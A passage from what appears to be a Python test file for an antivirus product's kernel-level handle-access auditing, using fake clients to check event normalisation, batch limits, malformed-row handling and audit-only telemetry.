                {"caller_process_id": 106, "target_process_id": 206,
                 "target_type": "process", "operation": "create",
                 "original_access": 0x20, "result_access": 0,
                 "flags": 0x20, "memory_guard_blocked": True},
            ]

    collected = {}
    rows = evaluate_client_batch(FakeR0Client(), collect=collected)
    assert [row["normalized"]["event"] for row in rows] == [
        "handle_access_audit", "handle_access_audit", "handle_access_audit",
        "handle_access_audit"]
    assert [row["blocked"] for row in rows] == [True, False, True, True]
    assert rows[0]["normalized"]["access_reduced_mask"] == 0x2
    assert rows[0]["normalized"]["thread_handle_guard"] is True
    assert rows[1]["normalized"]["memory_guard"] is True
    assert rows[1]["normalized"]["memory_guard_blocked"] is False
    assert rows[2]["normalized"]["memory_guard_blocked"] is True
    # A forged memory-guard-block flag without the memory-guard observation
    # bit cannot classify a generic rights reduction as a memory block.
    assert rows[3]["normalized"]["memory_guard_blocked"] is False
    assert len(collected["handles"]) == 7

    emitted = []
    signals = []

    class Sink:
        def _emit(self, kind, action, path="", verdict="info", score=0.0,
                  detail="", **extra):
            emitted.append({"kind": kind, "action": action, "verdict": verdict,
                            "detail": detail, **extra})

        def observe_external_signal(self, channel, signal, **payload):
            signals.append((channel, signal, payload))
            return False

    for row in rows:
        Guard._record_r0_telemetry(Sink(), row)
    assert [event["action"] for event in emitted] == [
        "r0_handle_access_reduced", "r0_handle_observed",
        "r0_handle_access_reduced", "r0_handle_access_reduced"]
    assert emitted[0]["thread_handle_guard"] is True
    assert emitted[2]["memory_guard_blocked"] is True
    assert all(event["verdict"] == "info" for event in emitted)
    assert len(signals) == 2
    assert all(item[0:2] == ("r0", "r0.handle_access_reduced_audit") for item in signals)
    assert all(item[2]["action_scope"] == "audit_only" for item in signals)
    assert all(item[2]["severity"] == "info" for item in signals)


def test_r0_handle_audit_batch_limit_and_old_client_compatibility() -> None:
    from dreamav.r0.defense import R0_HANDLE_EVENT_BATCH, evaluate_client_batch

    seen_limits = []

    class HandleClient:
        def drain_handle_events(self, limit):
            seen_limits.append(limit)
            return [
                {"caller_process_id": 1, "target_process_id": 2,
                 "original_access": 0x20, "result_access": 0,
                 "flags": 0x10, "memory_guard": True,
                 "memory_guard_blocked": True},
            ]

    rows = evaluate_client_batch(HandleClient(), handle_limit=999)
    assert seen_limits == [R0_HANDLE_EVENT_BATCH]
    assert rows[0]["normalized"]["memory_guard_blocked"] is True

    class OldClient:
        def drain_events(self, limit=128):
            return []

    assert evaluate_client_batch(OldClient()) == []


def test_r0_handle_event_bad_row_does_not_drop_valid_following_rows() -> None:
    from dreamav.r0.defense import evaluate_client_batch

    class MixedClient:
        def drain_handle_events(self, limit):
            return [
                {"caller_process_id": 1, "target_process_id": 2,
                 "original_access": object(), "result_access": 0,
                 "flags": 0x04},
                {"caller_process_id": 3, "target_process_id": 4,
                 "original_access": 0x02, "result_access": 0,
                 "flags": 0x04},
            ]

    rows = evaluate_client_batch(MixedClient())
    assert len(rows) == 1
    assert rows[0]["normalized"]["caller_pid"] == 3
